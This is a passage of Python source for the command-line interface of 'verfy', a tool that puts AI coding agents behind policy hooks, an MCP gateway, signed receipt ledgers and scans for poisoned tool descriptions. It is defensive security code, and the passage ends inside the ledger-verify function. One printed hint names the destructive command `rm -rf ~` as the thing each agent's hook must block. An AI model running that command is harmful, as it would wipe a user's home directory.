"""Command line interface: ``verfy <command>``."""

from __future__ import annotations

import argparse
import functools
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from urllib.parse import urlparse

from . import __version__
from . import agentfiles
from . import agents as agentlib
from . import posture as posturelib
from . import mcpserver
from . import report as reports
from . import bridge as bridges
from . import imports
from . import discover as cfgscan
from . import hook as hooks
from . import lock as locks
from . import packages as pkgs
from . import team as teamlib
from . import sandbox as sandboxes
from . import update as updates
from . import wrapcfg
from ._util import real_file
from .fileio import atomic_write
from .fileio import atomic_write
from .gateway import Gateway, verfy_home
from .hookenv import (  # noqa: F401 (names other modules and tests use from cli)
    _file_digest, _guard_home, _hook_fail_mode, _hook_policy, _hook_record, home_file, is_trusted, resolve_policy, trust_policy,
    trusted_policies,
)
from .mcp_client import MCPError, expand, list_tools, list_tools_http
from .policy import DEFAULT_POLICY, TEMPLATES, load_policy, policy_digest, tighten
from .precheck import check
from .receipts import Key, Ledger, key_id, public_from, read_ledger, receipt_hash, salted_digest, verify_ledger
from .recorder import RecordError
from .scanner import SEVERITY_RANK, scan, tool_pin

EXIT = {"allow": 0, "ask": 1, "deny": 2}
GRADES = "ABCDF"

_tty = sys.stdout.isatty() and not os.environ.get("NO_COLOR")


def c(text: str, code: str) -> str:
    return f"\033[{code}m{text}\033[0m" if _tty else text


VCOL = {"allow": "32", "ask": "33", "deny": "31"}
SCOL = {"critical": "31;1", "high": "31", "medium": "33", "low": "36", "info": "2"}
GCOL = {"A": "32", "B": "32", "C": "33", "D": "33", "F": "31;1"}


def default_policy_path(cwd: Path | None = None) -> Path | None:
    """Project policy, then the team policy pulled by `verfy team pull`, then the user policy."""
    for p in ((cwd or Path(".")) / "verfy.policy.json", home_file("team") / "policy.json", home_file("policy.json")):
        if real_file(p):
            return p
    return None


def lock_file(args=None) -> Path:
    given = getattr(args, "lock", None) if args is not None else None
    if given:
        return Path(given)
    if real_file(Path("verfy.lock")):
        return Path("verfy.lock")
    return home_file("verfy.lock")


def get_policy(args) -> dict:
    src = getattr(args, "policy", None)
    if src:
        return _guard_home(load_policy(src, workspace=getattr(args, "workspace", None)))
    return resolve_policy(workspace=getattr(args, "workspace", None), notice=True)


def get_key(path: str | None, create: bool = False) -> Key:
    p = Path(path) if path else home_file("key.json")
    if p.exists():
        return Key.load(p)
    if not create:
        raise SystemExit(f"verfy: no signing key at {p}. Run `verfy init` first.")
    k = Key.generate()
    k.save(p)
    print(f"[verfy] created signing key {k.kid} at {p}", file=sys.stderr)
    return k


# ---------------------------------------------------------------- init / keys

def cmd_init(args) -> int:
    home = verfy_home()
    home.mkdir(parents=True, exist_ok=True)
    kp = home / "key.json"
    if kp.exists() and not args.force:
        k = Key.load(kp)
        print(f"Signing key   {kp}  ({k.kid}, kept)")
    else:
        k = Key.generate()
        k.save(kp)
        print(f"Signing key   {kp}  ({k.kid}, new)")
    pp = Path("verfy.policy.json") if args.project else home / "policy.json"
    if pp.exists() and not args.force:
        print(f"Policy        {pp}  (kept)")
    elif args.template:
        pp.write_text(json.dumps(TEMPLATES[args.template]["policy"], indent=2) + "\n", "utf-8")
        if args.project:
            trust_policy(pp)
        print(f"Policy        {pp}  (new, template `{args.template}`; everything not listed uses the defaults)")
    else:
        starter = {
            "agent": "my-agent",
            "on_ask": "deny",
            "tools": {"deny": [], "ask": [], "trust": []},
            "network": {"allow": [], "unknown": "ask"},
            "payments": DEFAULT_POLICY["payments"],
            "rules": [],
        }
        pp.write_text(json.dumps(starter, indent=2) + "\n", "utf-8")
        print(f"Policy        {pp}  (new; everything not listed uses the defaults)")
    print(f"Ledger        {home / 'ledger.jsonl'}")
    print(f"Public key    {k.to_json(False)['public']}")
    known = updates.settings(home).get("mode")
    mode = args.updates or known or (_ask_update_mode() if _interactive() else "manual")
    if mode != known:
        updates.save_settings(home, mode=mode)
    how = "checked once a day, installed in the background" if mode == "auto" else "only when you run `verfy update`"
    print(f"Updates       {mode}: {how} (change with `verfy update --auto {'off' if mode == 'auto' else 'on'}`)")
    _init_mcp_summary()
    _print_protection()
    hook = args.hook
    agents = agentlib.found(Path.home())
    if hook is None and agents and _interactive():
        # asked, never assumed: it changes the agents' own settings
        items = agentlib.plan(agents, Path.home(), Path.cwd(), args.project, shutil.which("verfy") or "verfy",
                              launch=agentlib.launcher(shutil.which("verfy"), "plan"))
        print()
        _print_setup_plan(items)
        todo = [i for i in items if i["state"] in ("add", "wrap")]
        hook = bool(todo) and _ask_yes("Do all of this now? (a backup of every changed file is kept)")
        if not todo:
            print("Every agent found here is already set up.")
    if hook:
        if agentlib.BY_KEY["claude-code"] not in agents:  # --hook always meant Claude Code's hook
            agents.insert(0, agentlib.BY_KEY["claude-code"])
        items = agentlib.apply(agentlib.plan(agents, Path.home(), Path.cwd(), args.project, shutil.which("verfy") or "verfy",
                                             launch=agentlib.launcher(shutil.which("verfy"), "write")))
        _print_setup_done(items)
        if any(i["kind"] == "hook" and i["state"] != "error" for i in items):
            _daemon_on(False)
    elif hook is None and agents and not _interactive():
        # 0.77.0: said, not left out quietly: with no terminal to ask in, no agent's settings are changed
        names = ", ".join(a.label for a in agents[:4])
        print(f"\nHooks         NOT added: no terminal to ask in, and they change the settings of {names}.")
        print("              Add them with `verfy init --hook` or `verfy setup --write`.")
    code = args.code or os.environ.get("VERFY_ENROLL_CODE")
    if code:
        if not args.url:
            raise SystemExit("verfy init: --code needs --url, the Verfy Cloud address shown with the code in Dashboard > Devices")
        data = teamlib.enroll(home, args.url, code, k, args.name)
        print(f"Verfy Cloud   enrolled as {data['device_id']} with {data['url']}" + (f" for {data['org']}" if data.get("org") else "")
              + "; the private key stayed on this machine")
        try:
            res = teamlib.sync(home, home / "ledger.jsonl", k)
            now = f"{res['uploaded']} uploaded now"
        except teamlib.TeamError as e:
            now = f"none uploaded now: {e}"
        print(f"              receipts upload on their own, at most every 5 minutes ({now}; stop with `verfy team auto-sync off`)")
    print("\nNext:")
    print("  verfy scan --discover           the findings for each MCP server in your agents' configs")
    if not hook:
        print("  verfy setup --write             guard every agent found here at once: hooks and MCP gateway (`verfy setup` shows it first)")
    print("  verfy doctor --live             check that each agent's hook answers, lets `ls` run and stops `rm -rf ~`")
    print("  verfy wrap <config>             put the MCP servers of another config behind the gateway")
    if not code:
        print("  verfy team enroll --url URL --code CODE   connect this machine to Verfy Cloud (code from Dashboard > Devices)")
    return 0


def _init_mcp_summary() -> None:
    """One line about the MCP servers in this machine's configs; reads the config files only, starts nothing."""
    try:
        report = cfgscan.scan_configs(cfgscan.discover())
    except Exception as e:  # noqa: BLE001 (a broken config must not stop init)
        print(f"MCP servers   could not read the configs: {e}")
        return
    servers = report["servers"]
    if not servers:
        print("MCP servers   none found (looked in the MCP configs of Claude Code, Cursor, Codex, Gemini CLI, VS Code, Copilot, Windsurf and Claude Desktop)")
        return
    worst = [s["findings"][0]["severity"] for s in servers if s["findings"]]
    counts = ", ".join(f"{worst.count(sev)} {sev}" for sev in ("critical", "high", "medium", "low") if worst.count(sev))
    configs = len([cfg for cfg in report["configs"] if not cfg.get("error")])
    print(f"MCP servers   {len(servers)} in {configs} config(s): " + (f"{counts} (worst finding per server)" if counts else "no findings"))


def _claude_code_present() -> bool:
    return (Path.home() / ".claude").is_dir() or (Path.home() / ".claude.json").is_file() or shutil.which("claude") is not None


def _ask_yes(question: str) -> bool:
    try:
        answer = input(f"{question} [Y/n]: ").strip().lower()
    except EOFError:
        answer = ""
    return answer in ("", "y", "yes")


def _interactive() -> bool:
    return sys.stdin.isatty() and sys.stdout.isatty()


def _ask_update_mode() -> str:
    print()
    print("How should Verfy update itself?")
    print("  1  manual     only when you run `verfy update`; Verfy never goes online on its own (default)")
    print("  2  automatic  once a day, when you run a verfy command, check for a new version and install it in the background")
    try:
        answer = input("Choose 1 or 2 [1]: ").strip().lower()
    except EOFError:
        answer = ""
    print()
    return "auto" if answer in ("2", "a", "auto", "automatic") else "manual"


def cmd_policy_templates(args) -> int:
    width = max(len(n) for n in TEMPLATES)
    for name, t in TEMPLATES.items():
        print(f"{c(name.ljust(width), '1')}  {t['description']}")
    print("\nPreview one with `verfy policy show NAME`, use it with `verfy policy use NAME [--project]`.")
    return 0


def cmd_policy_show(args) -> int:
    print(json.dumps(TEMPLATES[args.name]["policy"], indent=2))
    return 0


def _policy_source() -> str:
    team, user = home_file("team") / "policy.json", home_file("policy.json")
    base = "your team's policy" if real_file(team) else (_short(user) if real_file(user) else "the defaults")
    return base + (" and ./verfy.policy.json" if real_file(Path("verfy.policy.json")) else "")


def _print_protection() -> None:
    from . import protection
    try:
        pol = resolve_policy()
    except (OSError, ValueError) as e:
        print(f"\nYour policy could not be read, so Verfy denies what it would ask about: {e}")
        return
    print("\n" + "\n".join(protection.lines(pol, _policy_source())))


def cmd_policy_status(args) -> int:
    from . import protection
    print("\n".join(protection.lines(get_policy(args), args.policy or _policy_source())))
    return 0


def cmd_policy_use(args) -> int:
    pp = Path("verfy.policy.json") if args.project else home_file("policy.json")
    new = json.dumps(TEMPLATES[args.name]["policy"], indent=2) + "\n"
    if pp.exists():
        if pp.read_text("utf-8") == new:
            print(f"{pp} already uses the `{args.name}` template.")
            return 0
        if not args.force:
            print(f"verfy: {pp} exists. Add --force to replace it (a backup is kept).", file=sys.stderr)
            return 1
        backup = pp.with_name(pp.name + f".bak-{int(time.time())}")
        shutil.copy2(pp, backup)
        print(f"Backup        {backup}")
    pp.parent.mkdir(parents=True, exist_ok=True)
    pp.write_text(new, "utf-8")
    if args.project:
        trust_policy(pp)
    print(f"Policy        {pp}  (template `{args.name}`; everything not listed uses the defaults)")
    return 0


def cmd_policy_trust(args) -> int:
    pp = Path(args.file)
    if not real_file(pp):
        print(f"verfy: no policy at {pp}", file=sys.stderr)
        return 3
    data = json.loads(pp.read_text("utf-8"))
    load_policy(data)  # a file that would not load should not be trusted
    trust_policy(pp)
    print(f"Trusted       {pp.resolve()}  ({_file_digest(pp)[:19]}…). If it changes, only its stricter settings apply until you trust it again.")
    if real_file(home_file("team") / "policy.json"):
        print("Your team's policy still wins: this file can only tighten it.")
    return 0


def cmd_policy_seal(args) -> int:
    """0.80.0: a person, at a terminal, accepts the policy files as they are now (policyseal.py)."""
    from . import cli029, policyseal
    if not cli029._person("verfy policy seal"):
        return 2
    sealed = []
    for p in policyseal.files():
        if real_file(p):
            load_policy(json.loads(p.read_text("utf-8")))  # a file that would not load is not sealed
            sealed.append(p)
    policyseal.seal(policyseal.files(), first_key=True)
    for p in sealed:
        print(f"Sealed        {p}: it applies as written. If it changes outside Verfy's commands, only its stricter settings apply.")
    if not sealed:
        print("No policy file of your own here; the defaults apply.")
    return 0


def cmd_update(args) -> int:
    home = verfy_home()
    if args.auto:
        mode = "auto" if args.auto == "on" else "manual"
        updates.save_settings(home, mode=mode)
        if mode == "auto":
            print("Automatic updates on: once a day, when you run a verfy command, Verfy checks for a new version and installs it in the background.")
        else:
            print("Automatic updates off: Verfy goes online to update only when you run `verfy update`.")
        return 0
    how = updates.method()
    try:
        latest = updates.latest(how)
    except updates.UpdateError as e:
        print(f"verfy update: {e}", file=sys.stderr)
        return 3
    updates.save_settings(home, checked_at=time.time())
    mode = updates.settings(home).get("mode", "manual")
    if not updates.newer(latest, __version__):
        print(f"verfy {__version__} is the newest version. Automatic updates: {'on' if mode == 'auto' else 'off'}.")
        return 0
    print(f"verfy {__version__} -> {latest} ({how} install)")
    if args.check:
        print("Run `verfy update` to install it.")
        return 1
    try:
        code = updates.run(how)
    except updates.UpdateError as e:
        print(f"verfy update: {e}", file=sys.stderr)
        return 3
    if code != 0:
        print(f"verfy update: the update did not finish (exit {code}); verfy {__version__} is still installed.", file=sys.stderr)
        return 3
    print(f"Updated to verfy {latest}. Open a new terminal to use it.")
    refresh = updates.refresh_command()
    if refresh:
        # 0.80.0: the hook command pins the files it checks first; the new copy writes it again with its own
        try:
            r = subprocess.run(refresh, capture_output=True, text=True, errors="replace", timeout=180)  # noqa: S603 - this Verfy
            ok = r.returncode == 0
        except (OSError, subprocess.TimeoutExpired):
            ok = False
        print(("No agent here has Verfy's hook; `verfy setup` shows what it would add." if "nothing to write again" in (r.stdout or "")
               else "Hooks written again for the new version.") if ok else
              "verfy update: could not write the hooks again; run `verfy setup --write` now, or the hooks refuse every call.",
              file=sys.stdout if ok else sys.stderr)
    # 0.73.0: the copy just installed checks itself against what verfy-dev/verfy published (PyPI wheel, provenance
    # attestation), so an update that came from somewhere else is noticed now, not later by hand
    me = [sys.executable] if getattr(sys, "frozen", False) else [sys.executable, "-m", "verfy"]
    try:
        check = subprocess.run([*me, "self-verify"], capture_output=True, text=True, errors="replace", timeout=180)  # noqa: S603 - this Verfy
    except (OSError, subprocess.TimeoutExpired) as e:
        print(f"verfy update: could not run `verfy self-verify` on the new copy ({e}); run it yourself.", file=sys.stderr)
        return 4
    if check.returncode != 0:
        print("verfy update: WARNING: the new copy does not check out against what verfy-dev/verfy published:", file=sys.stderr)
        print((check.stdout + check.stderr).strip()[-1500:], file=sys.stderr)
        return 4
    print("Checked: `verfy self-verify` matches what verfy-dev/verfy published.")
    return 0


def cmd_key(args) -> int:
    action = getattr(args, "action", None) or "show"
    if action in ("rotate", "verify-rotation"):  # 0.58.0 (keyrotate.py)
        from . import keyrotate
        if action == "rotate":
            from .cli029 import _person
            if not _person("verfy key rotate"):
                return 1
            try:
                out = keyrotate.rotate(verfy_home(), args.reason or "", force=args.force)
            except ValueError as e:
                print(f"verfy key rotate: {e}", file=sys.stderr)
                return 1
            print(f"New signing key {out['new_kid']} (was {out['old_kid']}; the old secret is deleted).")
            print(f"  statement, signed by both keys: {out['statement']}")
            if out["old_ledger"]:
                print(f"  the old ledger, closed and kept: {out['old_ledger']}")
            print("Check it: verfy key verify-rotation STATEMENT --old-ledger OLD --new-ledger ~/.verfy/ledger.jsonl")
            return 0
        if not args.file:
            print("verfy key verify-rotation STATEMENT [--old-ledger FILE] [--new-ledger FILE]", file=sys.stderr)
            return 2
        st = json.loads(Path(args.file).read_text("utf-8"))
        problems = keyrotate.verify_rotation(st, Path(args.old_ledger) if args.old_ledger else None, Path(args.new_ledger) if args.new_ledger else None)
        if problems:
            for x in problems:
                print(f"  - {x}")
            print("NOT VERIFIED")
            return 1
        print(f"VERIFIED {st['old_kid']} handed over to {st['new_kid']} at {st['at']}" + (", ledgers tied" if args.old_ledger or args.new_ledger else ""))
        return 0
    k = get_key(args.key)
    if args.json:
        print(json.dumps(k.to_json(False), indent=2))
    else:
        print(f"kid     {k.kid}\npublic  {k.to_json(False)['public']}")
    return 0


# ---------------------------------------------------------------- scan

def print_scan(report: dict) -> None:
    g = report["grade"]
    s = report["summary"]
    print(f"{c(report['server'], '1')}  grade {c(g, GCOL[g])}  {report['score']}/100  "
          f"{report['tool_count']} tools  ({s['critical']} critical, {s['high']} high, {s['medium']} medium, {s['low']} low)")
    for t in report["tools"]:
        caps = ", ".join(t["capabilities"]) or "no special capabilities"
        pin = f"  pin:{t['pin']}" if t["pin"] else ""
        print(f"  {c(t['grade'], GCOL[t['grade']])} {t['score']:>3}  {t['name']}  {c('[' + caps + ']', '2')}{pin}")
        for f in t["findings"]:
            where = f"  ({f['where']})" if f["where"] else ""
            print(f"         {c(f['severity'].upper().ljust(8), SCOL[f['severity']])} {f['rule']}  {f['message']}{c(where, '2')}")
    if report.get("removed_tools"):
        print(f"  removed since last pin: {', '.join(report['removed_tools'])}")


def _scan_one(name: str, data, args) -> dict:
    pins = None
    if args.lock:
        pins = locks.server_pins(locks.load_lock(args.lock), name) or {}
    return scan(data, name, pins)


def print_config_scan(report: dict) -> None:
    print(c("Verfy Scan (static config check)", "1") + "  " + c(report["note"], "2"))
    if not report["configs"]:
        print("  No MCP config files found (looked in the MCP configs of Claude Code, Cursor, Codex, Gemini CLI, VS Code, Copilot, Windsurf and Claude Desktop).")
    for cfg in report["configs"]:
        print(f"  config  {cfg['path']}  ({cfg['source']})" + (c("  " + cfg["error"], "31") if cfg.get("error") else ""))
    for s in report["servers"]:
        worst = s["findings"][0]["severity"] if s["findings"] else None
        mark = c(worst.upper(), SCOL[worst]) if worst else c("OK", "32")
        print(f"  {mark:<8} {s['server']}  [{s['transport']}]")
        for f in s["findings"]:
            print(f"           {c(f['severity'].upper().ljust(8), SCOL[f['severity']])} {f['rule']}  {f['message']}")
    if report.get("sandbox"):
        rules = ", ".join(f["rule"] for f in report["sandbox"])
        print(f"  sandbox  Claude Code's sandbox leaves things open ({rules}): `verfy sandbox status`. This does not change the exit code.")


def _stdio_launch(spec: dict) -> tuple[list[str], dict] | None:
    """How to start a stdio server from its MCP config entry, skipping a Verfy gateway in front of it. None for remote servers."""
    if "command" not in spec:
        return None
    cmd = [str(spec["command"]), *[str(a) for a in spec.get("args", [])]]
    if Path(cmd[0]).name.lower().startswith("verfy") and "--" in cmd:
        cmd = cmd[cmd.index("--") + 1:]
    env = {**os.environ, **{k: str(v) for k, v in (spec.get("env") or {}).items()}}
    exe = shutil.which(cmd[0], path=env.get("PATH"))  # finds npx.cmd and friends on Windows
    if exe:
        cmd[0] = exe
    return cmd, env


def _remote_target(spec: dict) -> tuple[str, dict[str, str]]:
    """The address and headers of a remote server, with ${VAR} filled in from the environment.
    `headers` is what most clients use; `http_headers`, `env_http_headers` and `bearer_token_env_var` are Codex CLI's."""
    env = os.environ
    url = expand(cfgscan.server_url(spec) or "", env, "the url")
    headers: dict[str, str] = {}
    for key in ("headers", "http_headers"):
        for k, v in (spec.get(key) or {}).items():
            headers[str(k)] = expand(str(v), env, f"header {k}")
    for k, var in (spec.get("env_http_headers") or {}).items():
        if str(var) not in env:
            raise MCPError(f"header {k} reads {var}, which is not set")
        headers[str(k)] = env[str(var)]
    if spec.get("bearer_token_env_var"):
        var = str(spec["bearer_token_env_var"])
        if var not in env:
            raise MCPError(f"bearer_token_env_var names {var}, which is not set")
        headers["Authorization"] = f"Bearer {env[var]}"
    return url, headers


def _live_server(spec: dict, timeout: float) -> dict | None:
    """Ask one configured server for its tools: start a stdio server, or call a remote one. None if the entry has neither."""
    spec = cfgscan.behind_gateway(spec) or spec
    launch = _stdio_launch(spec)
    if launch is not None:
        return list_tools(launch[0], timeout=timeout, env=launch[1])
    if cfgscan.server_url(spec):
        return list_tools_http(*_remote_target(spec), timeout=timeout)
    return None


def _live_tools(spec: dict, timeout: float) -> list[dict] | None:
    live = _live_server(spec, timeout)
    return None if live is None else live["tools"]


def _live_reports(found: list[dict], args) -> list[dict]:
    reports = []
    for cfg in found:
        for name, spec in cfg["servers"].items():
            try:
                tools = _live_tools(spec, args.timeout)
                if tools is None:
                    print(f"[verfy] skipping `{name}`: no command or url in its config", file=sys.stderr)
                    continue
                live = {"tools": tools}
            except MCPError as e:
                print(f"[verfy] {name}: {e}", file=sys.stderr)
                continue
            reports.append(_scan_one(name, live["tools"], args))
    return reports


def _scan_agent_files(args) -> int:
    """0.79.0: `verfy scan --agent-files`: skills, plugins, rules and instruction files, in the project and the home."""
    from . import agentfiles
    found = agentfiles.scan(Path.cwd(), Path.home())
    if args.json:
        print(json.dumps({"findings": found}, indent=2, ensure_ascii=False))
    else:
        if not found:
            print("No findings in the agents' instruction files, skills, commands, rules or plugins here (project and home).")
        for f in found:
            print(f"{f['severity']:<8} {f['rule']:<13} {f['file']}: {f['message']}")
    if getattr(args, "exit_zero", False):
        return 0
    worst = max((cfgscan.SEVERITY_RANK.get(f["severity"], 0) for f in found), default=0)
    return 2 if worst >= cfgscan.SEVERITY_RANK["high"] else (1 if worst >= cfgscan.SEVERITY_RANK["medium"] else 0)


def cmd_scan(args) -> int:
    if getattr(args, "agent_files", False):
        return _scan_agent_files(args)
    reports = []
    try:
        if args.discover or args.config:
            if args.discover:
                found = cfgscan.discover(extra=[Path(args.config)] if args.config else [])
            else:
                if not Path(args.config).is_file():
                    raise ValueError(f"no such config file: {args.config}")
                found = cfgscan.read_configs([("given", Path(args.config))])
            static = cfgscan.scan_configs(found)
            if _claude_code_present():
                static["sandbox"] = sandboxes.check(sandboxes.effective(Path.cwd(), Path.home()), [])
            if not args.live:
                if args.json:
                    print(json.dumps(static, indent=2, ensure_ascii=False))
                else:
                    print_config_scan(static)
                    if static["servers"]:
                        # 0.77.0: said plainly; a poisoned tool description is only seen once the server is asked for its tools
                        print(c("\nOnly the configs were read: no server was started, so no tool description was checked. "
                                "`verfy scan --config FILE --live` starts each server and reads what its tools say.", "33"))
                if getattr(args, "exit_zero", False):
                    return 0
                worst = max((cfgscan.SEVERITY_RANK[f["severity"]] for s in static["servers"] for f in s["findings"]), default=0)
                return 2 if worst >= cfgscan.SEVERITY_RANK["high"] else (1 if worst >= cfgscan.SEVERITY_RANK["medium"] else 0)
            if not args.json:
                print_config_scan(static)
                print(c("\n--live: starting each stdio server and asking each remote one for its tools (you asked for this).", "2"))
            reports = _live_reports(found, args)
        elif args.cmd:
            live = list_tools(args.cmd, timeout=args.timeout)
            reports.append(_scan_one(args.server or live["server"].get("name") or "server", live["tools"], args))
        else:
            if not args.file:
                raise SystemExit("verfy scan: give a file, `-` for stdin, --config FILE or -- COMMAND")
            text = sys.stdin.read() if args.file == "-" else Path(args.file).read_text("utf-8")
            reports.append(_scan_one(args.server or (Path(args.file).stem if args.file != "-" else "server"), json.loads(text), args))
    except (MCPError, ValueError, json.JSONDecodeError) as e:
        print(f"verfy scan: {e}", file=sys.stderr)
        return 3
    if args.json:
        print(json.dumps(reports[0] if len(reports) == 1 else reports, indent=2, ensure_ascii=False))
    else:
        for r in reports:
            print_scan(r)
    if args.fail_under:
        limit = GRADES.index(args.fail_under.upper())
        if any(GRADES.index(r["grade"]) > limit for r in reports):
            return 1
        return 0
    if getattr(args, "exit_zero", False):
        return 0
    # 0.77.0: the same exit codes as the scan of configs, so CI can stop on a finding: 2 high or critical, 1 medium
    worst = max((SEVERITY_RANK.get(f["severity"], 0) for r in reports for t in r.get("tools", []) for f in t.get("findings", [])),
                default=0)
    return 2 if worst >= SEVERITY_RANK["high"] else (1 if worst >= SEVERITY_RANK["medium"] else 0)


# ---------------------------------------------------------------- check

def print_check(r: dict) -> None:
    v = r["verdict"]
    print(f"{c(v.upper(), VCOL[v] + ';1')}  {r['tool']}  ({r['kind']})")
    for f in r["findings"]:
        print(f"  {c(f['verdict'].ljust(5), VCOL[f['verdict']])} {f['rule']}  {f['message']}")


def cmd_check(args) -> int:
    pol = get_policy(args)
    if args.args is not None or args.tool:
        try:
            arguments = json.loads(args.args) if args.args else {}
        except json.JSONDecodeError as e:
            raise SystemExit(f"verfy check: --args is not valid JSON: {e}")
        action = {"tool": args.tool or "tool", "server": args.server or "", "arguments": arguments}
    elif args.command or args.cmd:
        action = {"tool": "shell", "server": args.server or "", "arguments": {"command": " ".join(args.command or args.cmd)}}
        if getattr(args, "powershell", False):
            action["shell"] = "powershell"  # read the way PowerShell reads it, as for Claude Code's PowerShell tool (0.45.0)
    else:
        raise SystemExit("verfy check: give a shell command, or --tool NAME --args JSON")
    r = check(action, pol, {"spent_today": args.spent_today})
    from . import scripts
    scripts.apply(None, "check", [(action, r)], pol, os.getcwd(), full=True)  # and the scripts the command starts
    if args.json:
        print(json.dumps(r, indent=2, ensure_ascii=False))
    else:
        print_check(r)
    return EXIT[r["verdict"]]


# ---------------------------------------------------------------- proxy / wrap

def _remote_command(args) -> list[str]:
    """The bridge `verfy proxy --url` starts. A token stays in the environment: a command line is visible to other programs."""
    if args.cmd or not args.name:
        raise SystemExit("verfy proxy: use --url with --name and without a command after `--`")
    u = urlparse(args.url)
    if args.bearer_env:
        if args.bearer_env not in os.environ:
            raise SystemExit(f"verfy proxy: {args.bearer_env} is not set")
        if u.scheme != "https" and (u.hostname or "") not in cfgscan.LOCAL_HOSTS:
            raise SystemExit("verfy proxy: a token only goes over https://, because anyone on the network can read plain http")
        headers = json.loads(os.environ.get(bridges.HEADERS_ENV) or "{}")
        os.environ[bridges.HEADERS_ENV] = json.dumps({**headers, "Authorization": "Bearer ${" + args.bearer_env + "}"})
    if getattr(args, "oauth", False):
        if args.bearer_env:
            raise SystemExit("verfy proxy: --oauth or --bearer-env, not both")
        from . import oauth
        if oauth.load(verfy_home(), args.url) is None:
            raise SystemExit(f"verfy proxy: not signed in to {args.url}; run verfy oauth login {args.url} first")
        return [*self_command(), "bridge", "--url", args.url, "--oauth"]
    return [*self_command(), "bridge", "--url", args.url]


def self_command() -> list[str]:
    """How to start this same Verfy again: the standalone build itself, or the Python running it. Never a `verfy` found on
    PATH, which can be another version or another program."""
    if getattr(sys, "frozen", False):
        return [sys.executable]
    return [sys.executable, "-m", "verfy"]


def contain_command(cmd: list[str], pol_flag: list[str] | None = None) -> list[str]:
    from . import contain
    return contain.command(cmd, pol_flag)


def cmd_proxy(args) -> int:
    if args.url:
        args.cmd = _remote_command(args)
    if not args.cmd:
        raise SystemExit("verfy proxy: put the MCP server command after `--`, or give --url")
    pol = get_policy(args)
    key = get_key(args.key, create=True)
    name = args.name or Path(args.cmd[0]).name
    if getattr(args, "attest", False):
        # 0.63.0: refuse a server that is not what was pinned (verfy.attest.json), before it runs; sign what it is
        from .cli063 import proxy_attest
        sandbox = "contain" if getattr(args, "contain", False) else "watch" if getattr(args, "watch", False) else "none"
        why = proxy_attest(name, None if args.url else list(args.cmd), args.url, key, sandbox, verfy_home())
        if why:
            print(f"verfy proxy: refused to start {name}: {why}", file=sys.stderr)
            return 3
    if getattr(args, "watch", False) or getattr(args, "contain", False):
        # 0.61.0: the server under the watch too, so every program it starts while it runs is checked, not only its tools
        # 0.62.0 --contain: inside this system's sandbox as well, so its own writes and connections are held
        if args.url:
            raise SystemExit("verfy proxy: --watch and --contain are for a server that runs on this computer; a remote one runs elsewhere")
        os.environ["VERFY_WATCH_AGENT"] = f"mcp:{name}"
        pol_flag = ["--policy", args.policy] if args.policy else []
        if getattr(args, "contain", False):
            args.cmd = contain_command(args.cmd, pol_flag)
        else:
            args.cmd = [*self_command(), "run", "--watch", "--on-ask", "allow", *pol_flag, "--", *args.cmd]
    gw = Gateway(
        args.cmd, server=name, policy=pol, key=key,
        ledger_path=Path(args.ledger) if args.ledger else home_file("ledger.jsonl"),
        lock_path=lock_file(args), home=verfy_home(),
        scans_dir=home_file("scans"),
    )
    return gw.run()


def cmd_bridge(args) -> int:
    token = None
    if getattr(args, "oauth", False):
        from . import oauth

        def token(force: bool) -> str:
            return oauth.token(verfy_home(), args.url, force=force)
    try:
        return bridges.Bridge(args.url, bridges.headers_from_env(), token=token).run()
    except MCPError as e:
        print(f"verfy bridge: {e}", file=sys.stderr)
        return 3


def _wrap_exe(path: Path) -> str:
    """A config in this project goes into git, so it must not name a path on this machine."""
    return "verfy" if Path.cwd().resolve() in path.resolve().parents else (shutil.which("verfy") or "verfy")


def _write_with_backup(path: Path, text: str) -> Path:
    backup = path.with_suffix(path.suffix + ".verfy-backup")
    shutil.copyfile(path, backup)
    path.write_text(text, "utf-8")
    return backup


def cmd_wrap(args) -> int:
    path = Path(args.config)
    try:
        text, cfg, wrapped, left = wrapcfg.wrap_text(path, path.read_text("utf-8"), _wrap_exe(path), ["--policy", args.policy] if args.policy else [])
    except ValueError as e:
        raise SystemExit(f"verfy wrap: {e}") from None
    if not wrapcfg.servers_key(cfg):
        raise SystemExit("verfy wrap: no `mcpServers` in that file")
    if args.write:
        backup = _write_with_backup(path, text)
        print(f"Wrapped {len(wrapped)} server(s): {', '.join(wrapped) or 'none'}. Backup: {backup}", file=sys.stderr)
    else:
        sys.stdout.write(json.dumps(wrapcfg.hidden_values(cfg), indent=2, ensure_ascii=False) + "\n")
        print(f"[verfy] would wrap: {', '.join(wrapped) or 'nothing'} (add --write to save; values in env and headers are shown as ***"
              + ("; shown as JSON, the file stays TOML" if path.suffix.lower() == ".toml" else "") + ")", file=sys.stderr)
    for name, why in left.items():
        if why != "already behind the gateway":
            print(f"[verfy] left {name} as it is: {why}", file=sys.stderr)
    return 0


# ---------------------------------------------------------------- ledger

def _ledger_path(args) -> Path:
    return Path(args.ledger) if args.ledger else home_file("ledger.jsonl")


def cmd_ledger_verify(args) -> int:
    path = _ledger_path(args)
    try:
        receipts = read_ledger(path)
    except ValueError as e:
        print(f"{c('FAILED', '31;1')}  {path}: {e}")
        return 1
    pub = public_from(args.pub) if args.pub else get_key(args.key).public
    kid = getattr(args, "kid", None) or key_id(pub)
    if getattr(args, "kid", None) or getattr(args, "start_after", None):
        receipts = [r for r in receipts if isinstance(r, dict) and r.get("kid") == kid]
    start_prev = getattr(args, "start_after", None)
    start_seq = receipts[0].get("seq", 0) if start_prev and receipts and isinstance(receipts[0].get("seq"), int) else 0
    res = verify_ledger(receipts, pub, start_prev=start_prev, start_seq=start_seq)
    from .passkeys import check_ledger
    # the chain and the approvals in it are two claims, scored apart (AER-1's five outcomes for the approvals)
    require = bool(getattr(args, "require_passkey", False) is True)
    approvals = check_ledger(receipts, require=require)
    chain_ok = res["ok"]
    form_only = bool(res["errors"]) and all(str(e.get("error", "")).startswith("unresolvable record") for e in res["errors"])
    res["chain"] = {"ok": chain_ok, "outcome": "verified" if chain_ok else ("rejected: unresolvable record" if form_only else "verification failed")}
    res["approvals"] = {"outcomes": approvals["outcomes"], "errors": approvals["errors"], "items": approvals["items"]}
    if approvals["checked"]:
        res["passkey_approvals"] = approvals["checked"]
    if approvals["errors"]:
        res["ok"] = False
    if not res["count"]:
        res["chain"]["outcome"] = "absent"
        print(json.dumps(res, indent=2) if args.json else f"{c('NOTHING TO VERIFY', '33;1')}  {path} holds no receipts.")
        return 1 if args.ledger else 0  # a file someone handed over, or a machine that has done nothing yet
    if args.json:
        print(json.dumps(res, indent=2))
        return 0 if res["ok"] else 1
    if chain_ok:
